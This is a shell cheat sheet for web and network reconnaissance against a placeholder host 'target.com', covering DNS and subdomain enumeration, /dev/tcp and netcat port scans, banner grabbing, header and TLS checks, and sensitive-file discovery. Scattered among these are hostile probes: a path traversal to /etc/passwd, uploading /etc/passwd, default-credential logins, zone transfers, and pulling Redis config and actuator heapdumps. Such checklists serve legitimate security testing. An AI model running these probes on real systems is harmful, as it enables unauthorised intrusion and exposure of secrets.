# ============================================
# 1) DNS & RECON
# ============================================
dig target.com +short
dig target.com A +short
dig target.com AAAA +short
dig target.com MX +short
dig target.com NS +short
dig target.com TXT +short
dig target.com SOA +short
dig target.com CAA +short
dig target.com SRV +short
dig target.com DS +short
dig target.com DNSKEY +short
dig target.com ANY +short
dig +trace target.com
dig +short target.com @1.1.1.1
dig +short target.com @8.8.8.8
dig +short target.com @9.9.9.9
dig +short target.com @208.67.222.222
dig +noall +answer target.com
dig +nocmd target.com any +multiline +noall +answer
dig +short CHAOS TXT version.bind @target.com
dig +short CHAOS TXT hostname.bind @target.com
dig axfr target.com @ns1.target.com
dig axfr target.com @ns2.target.com
dig +short -x 1.2.3.4
dig +short _dmarc.target.com TXT
dig +short default._domainkey.target.com TXT
dig +short _domainkey.target.com TXT
dig +short _acme-challenge.target.com TXT
dig +short autodiscover.target.com
dig +short mail.target.com
dig +short vpn.target.com
dig +short admin.target.com
dig +short dev.target.com
dig +short staging.target.com
dig +short api.target.com
dig +short test.target.com
dig +short ftp.target.com
dig +short cpanel.target.com
dig +short webmail.target.com
dig +short smtp.target.com
host target.com
host -t A target.com
host -t AAAA target.com
host -t MX target.com
host -t NS target.com
host -t TXT target.com
host -t SOA target.com
host -t CAA target.com
host -a target.com
whois target.com
whois 1.2.3.4
whois -h whois.arin.net 1.2.3.4
whois -h whois.ripe.net 1.2.3.4
whois -h whois.apnic.net 1.2.3.4

# ============================================
# 2) SUBDOMAIN ENUMERATION
# ============================================
for s in www mail ftp smtp pop imap webmail ns1 ns2 ns3 ns4 cpanel whm autodiscover autoconfig; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in dev staging test qa uat prod beta alpha demo sandbox preprod preview; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in api api-v1 api-v2 apis gateway backend frontend app apps mobile m admin; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in cdn static assets img images media files upload uploads downloads dl; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in blog shop store pay payment checkout secure login sso auth oauth id identity; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in vpn remote rdp ssh ftp sftp git svn jenkins ci cd drone; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in db mysql postgres mssql mongo redis cache rabbit kafka es search solr; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in monitor metrics grafana kibana prometheus status health check ping; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in docs wiki help support forum community kb knowledge; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in intranet extranet portal dashboard console panel admin1 admin2; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in aws azure gcp cloud s3 bucket storage blob file files1 files2; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in mx1 mx2 mx3 mail1 mail2 mail3 smtp1 smtp2 relay gateway; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in staging-dev test1 test2 test3 prod1 prod2 beta1 beta2; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in corp internal private hidden secret backup old new v1 v2 v3; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in ldap ad dc1 dc2 exchange owa lync skype teams sharepoint; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in gitlab gitea bitbucket jira confluence nexus artifactory repo; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in docker k8s kubernetes kube swarm rancher openshift; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in stage stages stg acc accept acceptance demo2 ppr prd prelive; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in prod-lb prod1 prod2 lb1 lb2 haproxy nginx apache; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in auth1 auth2 login1 login2 sso1 sso2 idp sp saml; do dig +short $s.target.com | grep -q . && echo "$s.target.com => $(dig +short $s.target.com)"; done
for s in www mail dev staging test api admin cpanel webmail; do host -t A $s.target.com | grep -v "not found"; done
for s in www mail dev staging test api admin cpanel webmail; do curl -s -o /dev/null -w "%{http_code} $s.target.com\n" http://$s.target.com; done

# ============================================
# 3) PORT SCAN (bash /dev/tcp)
# ============================================
for p in 21 22 23 25 53 80 110 111 135 139 143 443 445 993 995 1723 3306 3389 5432 5900 6379 8080 8443 9200 27017; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 20 21 22 23 24 25 26 53 67 68 69 70 79 80 81 82 83 84 85 88 89; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 90 99 100 101 102 105 106 109 110 111 113 115 117 119 123 135 137 138 139 143; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 161 162 163 179 199 211 212 222 254 255 256 259 264 280 301 306 311 340 366 389; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 406 407 416 417 425 427 443 444 445 458 464 465 481 497 500 512 513 514 515; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 524 541 543 544 545 548 554 555 563 587 593 616 617 625 631 636 646 648 666 667; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 668 683 687 691 700 705 711 714 720 722 726 749 765 777 783 787 800 801 808; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 843 873 880 888 898 900 901 902 903 911 912 981 987 990 992 993 994 995 999; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 1000 1001 1010 1023 1024 1025 1026 1027 1028 1029 1080 1081 1100 1111 1234 1241 1311 1337 1352 1414; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 1433 1434 1443 1521 1526 1533 1540 1550 1560 1583 1594 1600 1650 1666 1688 1701 1723 1755 1801 1812; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 1900 1935 1947 1984 2000 2001 2002 2003 2004 2005 2010 2020 2022 2030 2033 2049 2064 2065 2068 2100; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 2121 2144 2161 2170 2181 2190 2191 2222 2242 2301 2302 2323 2332 2381 2401 2404 2406 2424 2483 2484; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 2525 2556 2600 2601 2602 2603 2604 2605 2607 2608 2700 2701 2702 2710 2809 2827 2869 2875 2909 2947; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 3000 3001 3002 3003 3005 3006 3007 3010 3011 3017 3020 3030 3031 3033 3050 3052 3071 3077 3128 3129; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 3168 3200 3210 3220 3260 3261 3268 3269 3270 3283 3300 3301 3306 3323 3333 3351 3352 3386 3389 3390; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 3400 3456 3478 3479 3480 3541 3542 3551 3632 3689 3690 3703 3777 3784 3785 3800 3801 3802 3871 3900; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 4000 4001 4002 4003 4004 4005 4006 4010 4045 4111 4125 4200 4224 4242 4321 4343 4443 4444 4480 4500; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 4502 4505 4506 4550 4567 4646 4664 4672 4899 4949 5000 5001 5002 5003 5004 5005 5006 5007 5008 5009; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 5010 5011 5020 5030 5040 5050 5060 5061 5080 5081 5090 5093 5100 5101 5104 5105 5120 5150 5190 5200; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 5222 5225 5226 5232 5236 5250 5269 5280 5298 5300 5310 5353 5355 5400 5432 5433 5440 5450 5460 5498; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 5500 5501 5510 5520 5530 5540 5550 5555 5556 5557 5558 5560 5566 5577 5580 5599 5600 5601 5631 5632; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 5666 5672 5680 5683 5700 5723 5800 5801 5802 5803 5900 5901 5902 5903 5904 5906 5907 5910 5911 5912; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 5984 5985 5986 5987 5988 5989 5999 6000 6001 6002 6003 6004 6005 6006 6007 6008 6009 6010 6011 6012; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6020 6021 6022 6023 6024 6025 6026 6027 6028 6029 6030 6050 6051 6060 6061 6062 6063 6064 6065 6066; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6070 6080 6081 6082 6083 6084 6085 6086 6087 6088 6089 6090 6100 6101 6102 6103 6104 6105 6106 6107; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6108 6109 6110 6111 6112 6113 6114 6115 6116 6117 6118 6119 6120 6121 6122 6123 6124 6125 6126 6127; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6128 6129 6130 6140 6150 6160 6161 6162 6163 6170 6200 6201 6202 6250 6251 6252 6300 6301 6302 6303; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6310 6311 6312 6320 6321 6322 6323 6324 6325 6343 6346 6347 6350 6355 6360 6363 6379 6380 6381 6382; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6383 6384 6385 6386 6387 6388 6389 6390 6400 6401 6402 6403 6404 6405 6406 6407 6408 6409 6410 6500; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 6501 6502 6503 6504 6510 6511 6520 6521 6530 6531 6540 6541 6550 6551 6555 6556 6557 6558 6559 6560; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 7000 7001 7002 7003 7004 7005 7006 7007 7008 7009 7010 7011 7012 7013 7014 7015 7016 7017 7018 7019; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 7020 7021 7022 7023 7024 7025 7030 7040 7050 7070 7080 7090 7100 7111 7123 7161 7171 7200 7222 7272; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 7300 7301 7302 7303 7304 7305 7306 7307 7308 7309 7310 7320 7330 7340 7350 7360 7370 7380 7390 7400; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8000 8001 8002 8003 8004 8005 8006 8007 8008 8009 8010 8011 8012 8013 8014 8015 8016 8017 8018 8019; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8020 8021 8022 8023 8024 8025 8026 8027 8028 8029 8030 8031 8032 8033 8034 8035 8036 8037 8038 8039; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8040 8041 8042 8043 8044 8045 8046 8047 8048 8049 8050 8051 8052 8053 8054 8055 8056 8057 8058 8059; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8060 8061 8062 8063 8064 8065 8066 8067 8068 8069 8070 8071 8072 8073 8074 8075 8076 8077 8078 8079; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8080 8081 8082 8083 8084 8085 8086 8087 8088 8089 8090 8091 8092 8093 8094 8095 8096 8097 8098 8099; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8100 8101 8111 8118 8123 8128 8161 8181 8182 8200 8222 8243 8244 8250 8260 8270 8280 8281 8290 8300; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8400 8401 8402 8403 8404 8405 8406 8407 8408 8409 8410 8411 8412 8413 8414 8415 8416 8417 8418 8419; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8420 8421 8422 8423 8424 8425 8426 8427 8428 8429 8430 8431 8432 8433 8434 8435 8436 8437 8438 8439; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8440 8441 8442 8443 8444 8445 8446 8447 8448 8449 8450 8451 8452 8453 8454 8455 8456 8457 8458 8459; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8500 8501 8502 8503 8504 8505 8506 8507 8508 8509 8510 8511 8512 8513 8514 8515 8516 8517 8518 8519; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8600 8601 8602 8603 8604 8605 8606 8607 8608 8609 8610 8611 8612 8613 8614 8615 8616 8617 8618 8619; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8700 8701 8702 8703 8704 8705 8706 8707 8708 8709 8710 8711 8712 8713 8714 8715 8716 8717 8718 8719; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8800 8801 8802 8803 8804 8805 8806 8807 8808 8809 8810 8811 8812 8813 8814 8815 8816 8817 8818 8819; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8880 8881 8882 8883 8884 8885 8886 8887 8888 8889 8890 8891 8892 8893 8894 8895 8896 8897 8898 8899; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 8983 8990 8999 9000 9001 9002 9003 9004 9005 9006 9007 9008 9009 9010 9011 9012 9013 9014 9015 9016; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9090 9091 9092 9093 9094 9095 9096 9097 9098 9099 9100 9101 9102 9103 9104 9105 9106 9107 9108 9109; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9200 9201 9202 9203 9204 9205 9206 9207 9208 9209 9210 9211 9212 9213 9214 9215 9216 9217 9218 9219; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9300 9301 9302 9303 9304 9305 9306 9307 9308 9309 9310 9311 9312 9313 9314 9315 9316 9317 9318 9319; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9400 9401 9402 9403 9404 9405 9406 9407 9408 9409 9410 9411 9412 9413 9414 9415 9416 9417 9418 9419; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9500 9501 9502 9503 9504 9505 9506 9507 9508 9509 9510 9511 9512 9513 9514 9515 9516 9517 9518 9519; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9600 9601 9602 9603 9604 9605 9606 9607 9608 9609 9610 9611 9612 9613 9614 9615 9616 9617 9618 9619; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9700 9701 9702 9703 9704 9705 9706 9707 9708 9709 9710 9711 9712 9713 9714 9715 9716 9717 9718 9719; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9800 9801 9802 9803 9804 9805 9806 9807 9808 9809 9810 9811 9812 9813 9814 9815 9816 9817 9818 9819; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 9900 9901 9902 9903 9904 9905 9906 9907 9908 9909 9910 9911 9912 9913 9914 9915 9916 9917 9918 9919; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in 10000 10001 10002 10003 10004 10005 10006 10007 10008 10009 10010 10080 10443 11211 15672 16379 25565; do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in $(seq 1 100); do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done
for p in $(seq 1 1024); do (echo >/dev/tcp/target.com/$p) 2>/dev/null && echo "$p OPEN"; done

# ============================================
# 4) NETCAT SCAN
# ============================================
nc -zv target.com 80
nc -zv target.com 443
nc -zv target.com 22
nc -zv target.com 21
nc -zv target.com 25
nc -zv target.com 3306
nc -zv target.com 5432
nc -zv target.com 6379
nc -zv target.com 8080
nc -zv target.com 8443
nc -zvw3 target.com 22 80 443
nc -zvw3 target.com 21 22 23 25 53 80 110 143 443 465 587 993 995 3306 5432 6379 8080 8443
nc -zvw1 target.com 1-100
nc -zvw1 target.com 100-200
nc -zvw1 target.com 8000-8100
nc -zvw1 target.com 9000-9100
nc -vz -u target.com 53
nc -vz -u target.com 161
nc -vz -u target.com 123
nc -vz -u target.com 69

# ============================================
# 5) BANNER GRAB
# ============================================
printf "HEAD / HTTP/1.1\r\nHost: target.com\r\n\r\n" | nc -w3 target.com 80
printf "GET / HTTP/1.0\r\n\r\n" | nc -w3 target.com 80
printf "GET / HTTP/1.1\r\nHost: target.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n" | nc -w3 target.com 80
printf "OPTIONS / HTTP/1.1\r\nHost: target.com\r\n\r\n" | nc -w3 target.com 80
printf "TRACE / HTTP/1.1\r\nHost: target.com\r\n\r\n" | nc -w3 target.com 80
printf "GET / HTTP/1.1\r\nHost: target.com\r\nConnection: close\r\n\r\n" | nc -w3 target.com 80
echo "" | nc -w3 target.com 22
echo "" | nc -w3 target.com 21
echo "EHLO test\r\n" | nc -w3 target.com 25
echo "HELP\r\n" | nc -w3 target.com 25
printf "HELO test\r\nMAIL FROM:<a@b.c>\r\nRCPT TO:<admin@target.com>\r\nVRFY root\r\nQUIT\r\n" | nc -w5 target.com 25
echo "" | nc -w3 target.com 110
printf "USER test\r\nPASS test\r\nQUIT\r\n" | nc -w3 target.com 110
echo "" | nc -w3 target.com 143
echo "" | nc -w3 target.com 993
echo "" | nc -w3 target.com 995
echo "" | nc -w3 target.com 3306
echo "" | nc -w3 target.com 5432
echo "" | nc -w3 target.com 6379
printf "PING\r\n" | nc -w3 target.com 6379
printf "INFO\r\n" | nc -w3 target.com 6379
printf "CONFIG GET *\r\n" | nc -w3 target.com 6379
echo "" | nc -w3 target.com 11211
printf "stats\r\n" | nc -w3 target.com 11211
printf "version\r\n" | nc -w3 target.com 11211
echo "" | nc -w3 target.com 27017
echo "" | nc -w3 target.com 9200
curl -s http://target.com:9200/
curl -s http://target.com:9200/_cat/indices
curl -s http://target.com:9200/_cluster/health
curl -s http://target.com:2375/version
curl -s http://target.com:2375/containers/json
curl -s http://target.com:2375/images/json
curl -s http://target.com:8500/v1/catalog/services
curl -s -i http://target.com:8080/
curl -s http://target.com:8080/manager/html
curl -s http://target.com:8080/actuator
curl -s http://target.com:8080/actuator/env
curl -s http://target.com:8080/actuator/health
curl -s http://target.com:8080/actuator/mappings
curl -s http://target.com:8080/actuator/beans
curl -s http://target.com:8080/actuator/configprops
curl -s http://target.com:8080/actuator/heapdump -o heapdump.bin
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | head -30
openssl s_client -connect target.com:8443 -servername target.com </dev/null 2>/dev/null | head -30

# ============================================
# 6) CURL BASIC
# ============================================
curl -s -i https://target.com
curl -s -I https://target.com
curl -s -v https://target.com
curl -s -o /dev/null -w "%{http_code} %{time_total} %{size_download}\n" https://target.com
curl -sL https://target.com
curl -sL -o /dev/null -w "%{url_effective}\n" https://target.com
curl -s --http1.0 https://target.com
curl -s --http1.1 https://target.com
curl -s --http2 https://target.com
curl -s -A "Mozilla/5.0" https://target.com
curl -s -A "Googlebot/2.1" https://target.com
curl -s -A "Bingbot/2.0" https://target.com
curl -s -A "" https://target.com
curl -s -e "https://google.com" https://target.com
curl -s -H "Accept: */*" https://target.com
curl -s -H "Accept-Language: ar" https://target.com
curl -s -H "Connection: close" https://target.com
curl -s --compressed https://target.com
curl -s --insecure https://target.com
curl -s --max-time 5 https://target.com
curl -s --connect-timeout 3 https://target.com
curl -s --retry 2 https://target.com
curl -s --raw https://target.com
curl -s --path-as-is https://target.com/../etc/passwd
curl -s -b "test=1" https://target.com
curl -s -c cookies.txt https://target.com
curl -s -b cookies.txt https://target.com
curl -s -d "user=admin&pass=admin" https://target.com/login
curl -s -F "file=@/etc/passwd" https://target.com/upload
curl -s -T /etc/passwd https://target.com/upload
curl -s --tlsv1.2 https://target.com
curl -s --tlsv1.3 https://target.com
curl -s --tls-max 1.2 https://target.com
curl -s --trace-ascii trace.txt https://target.com

# ============================================
# 7) HTTP METHODS
# ============================================
curl -s -X GET -i https://target.com
curl -s -X POST -d "a=1" -i https://target.com
curl -s -X PUT -d "a=1" -i https://target.com
curl -s -X DELETE -i https://target.com
curl -s -X OPTIONS -i https://target.com
curl -s -X TRACE -i https://target.com
curl -s -X PATCH -d "a=1" -i https://target.com
curl -s -X CONNECT -i https://target.com
curl -s -X PROPFIND -i https://target.com
curl -s -X PROPPATCH -i https://target.com
curl -s -X MKCOL -i https://target.com
curl -s -X COPY -H "Destination: /x" -i https://target.com
curl -s -X MOVE -H "Destination: /x" -i https://target.com
curl -s -X LOCK -i https://target.com
curl -s -X UNLOCK -i https://target.com
curl -s -X SEARCH -i https://target.com
curl -s -X REPORT -i https://target.com
curl -s -X MKACTIVITY -i https://target.com
curl -s -X CHECKOUT -i https://target.com
curl -s -X MERGE -i https://target.com
curl -s -X NOTIFY -i https://target.com
curl -s -X SUBSCRIBE -i https://target.com
curl -s -X UNSUBSCRIBE -i https://target.com
curl -s -X PURGE -i https://target.com
curl -s -X LINK -i https://target.com
curl -s -X UNLINK -i https://target.com
curl -s -X MKCALENDAR -i https://target.com
curl -s -X POST -H "Content-Length: 0" -i https://target.com
curl -s -X POST -H "Content-Type: application/json" -d '{}' -i https://target.com
curl -s -X POST -H "Content-Type: application/xml" -d '<?xml version="1.0"?><x/>' -i https://target.com
curl -s -X OPTIONS -i https://target.com | grep -i "allow"
curl -s -X OPTIONS -i https://target.com/admin | grep -i "allow"
curl -s -X OPTIONS -i https://target.com/api | grep -i "allow"
curl -s -X TRACE -i https://target.com | grep -i "TRACE"

# ============================================
# 8) SECURITY HEADERS
# ============================================
curl -s -I https://target.com | grep -i "strict-transport-security"
curl -s -I https://target.com | grep -i "content-security-policy"
curl -s -I https://target.com | grep -i "x-frame-options"
curl -s -I https://target.com | grep -i "x-content-type-options"
curl -s -I https://target.com | grep -i "x-xss-protection"
curl -s -I https://target.com | grep -i "referrer-policy"
curl -s -I https://target.com | grep -i "permissions-policy"
curl -s -I https://target.com | grep -i "feature-policy"
curl -s -I https://target.com | grep -i "expect-ct"
curl -s -I https://target.com | grep -i "cross-origin-opener-policy"
curl -s -I https://target.com | grep -i "cross-origin-embedder-policy"
curl -s -I https://target.com | grep -i "cross-origin-resource-policy"
curl -s -I https://target.com | grep -i "clear-site-data"
curl -s -I https://target.com | grep -i "public-key-pins"
curl -s -I https://target.com | grep -i "server"
curl -s -I https://target.com | grep -i "x-powered-by"
curl -s -I https://target.com | grep -i "x-aspnet-version"
curl -s -I https://target.com | grep -i "x-generator"
curl -s -I https://target.com | grep -i "x-drupal-cache"
curl -s -I https://target.com | grep -i "x-runtime"
curl -s -I https://target.com | grep -i "x-request-id"
curl -s -I https://target.com | grep -i "x-debug-token"
curl -s -I https://target.com | grep -i "x-varnish"
curl -s -I https://target.com | grep -i "via"
curl -s -I https://target.com | grep -i "x-cache"
curl -s -I https://target.com | grep -i "cf-ray"
curl -s -I https://target.com | grep -i "x-sucuri"
curl -s -I https://target.com | grep -i "x-amz"
curl -s -I https://target.com | grep -i "x-azure"
curl -s -I https://target.com | grep -i "x-goog"
curl -s -I https://target.com | grep -i "access-control-allow-origin"
curl -s -I https://target.com | grep -i "access-control-allow-credentials"
curl -s -I https://target.com | grep -i "access-control-allow-methods"
curl -s -I https://target.com | grep -i "access-control-allow-headers"
curl -s -I https://target.com | grep -i "set-cookie"
curl -s -I https://target.com | grep -i "set-cookie" | grep -i "secure"
curl -s -I https://target.com | grep -i "set-cookie" | grep -i "httponly"
curl -s -I https://target.com | grep -i "set-cookie" | grep -i "samesite"
curl -s -I https://target.com | grep -i "www-authenticate"
curl -s -I https://target.com | grep -i "location"
curl -s -I https://target.com | grep -i "content-type"
curl -s -I https://target.com | grep -i "content-length"
curl -s -I https://target.com | grep -i "content-encoding"
curl -s -I https://target.com | grep -i "etag"
curl -s -I https://target.com | grep -i "last-modified"
curl -s -D - -o /dev/null https://target.com | sort -u

# ============================================
# 9) SSL / TLS
# ============================================
openssl s_client -connect target.com:443 -servername target.com </dev/null
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -dates
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -subject
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -issuer
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -serial
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -fingerprint
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -fingerprint -sha256
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -text
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A2 "Subject Alternative Name"
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | openssl x509 -noout -text | grep -i "signature algorithm"
openssl s_client -connect target.com:443 -tls1 </dev/null 2>&1 | grep -iE "handshake|Protocol"
openssl s_client -connect target.com:443 -tls1_1 </dev/null 2>&1 | grep -iE "handshake|Protocol"
openssl s_client -connect target.com:443 -tls1_2 </dev/null 2>&1 | grep -iE "handshake|Protocol"
openssl s_client -connect target.com:443 -tls1_3 </dev/null 2>&1 | grep -iE "handshake|Protocol"
openssl s_client -connect target.com:443 -ssl3 </dev/null 2>&1 | grep -iE "handshake|Protocol"
openssl s_client -connect target.com:443 -cipher 'NULL' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -cipher 'EXPORT' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -cipher 'LOW' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -cipher 'RC4' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -cipher 'DES' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -cipher '3DES' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -cipher 'MD5' </dev/null 2>&1 | grep -i "cipher is"
openssl s_client -connect target.com:443 -servername target.com </dev/null 2>/dev/null | grep -i "verify return code"
openssl s_client -connect target.com:443 -servername target.com -status </dev/null 2>/dev/null | grep -i "OCSP"
openssl s_client -connect target.com:443 -servername target.com -brief </dev/null 2>&1
openssl s_client -connect target.com:587 -starttls smtp </dev/null 2>/dev/null | head -20
openssl s_client -connect target.com:110 -starttls pop3 </dev/null 2>/dev/null | head -20
openssl s_client -connect target.com:143 -starttls imap </dev/null 2>/dev/null | head -20
openssl s_client -connect target.com:25 -starttls smtp </dev/null 2>/dev/null | head -20
openssl s_client -connect target.com:389 -starttls ldap </dev/null 2>/dev/null | head -20

# ============================================
# 10) SENSITIVE FILES
# ============================================
for f in robots.txt sitemap.xml crossdomain.xml .htaccess .htpasswd .DS_Store web.config package.json composer.json .git/config .env; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in .git/HEAD .git/logs/HEAD .git/refs/heads/master .svn/entries .svn/wc.db .hg/requires .bzr/README; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in .env.local .env.prod .env.dev .env.staging .env.backup .env.example .env.sample; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in backup.sql backup.zip backup.tar.gz dump.sql db.sql database.sql db_backup.sql; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in admin admin/ admin.php admin.html admin/login administrator wp-admin wp-login.php login login.php user admin1 manager; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in api api/ api/v1 api/v2 api/v3 api/docs api/swagger swagger.json openapi.json; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in server-status server-info phpinfo.php info.php test.php debug.php console actuator actuator/env actuator/health; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
for f in .well-known/security.txt security.txt humans.txt README.md CHANGELOG.md LICENSE.txt; do code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/$f); echo "$code /$f"; done
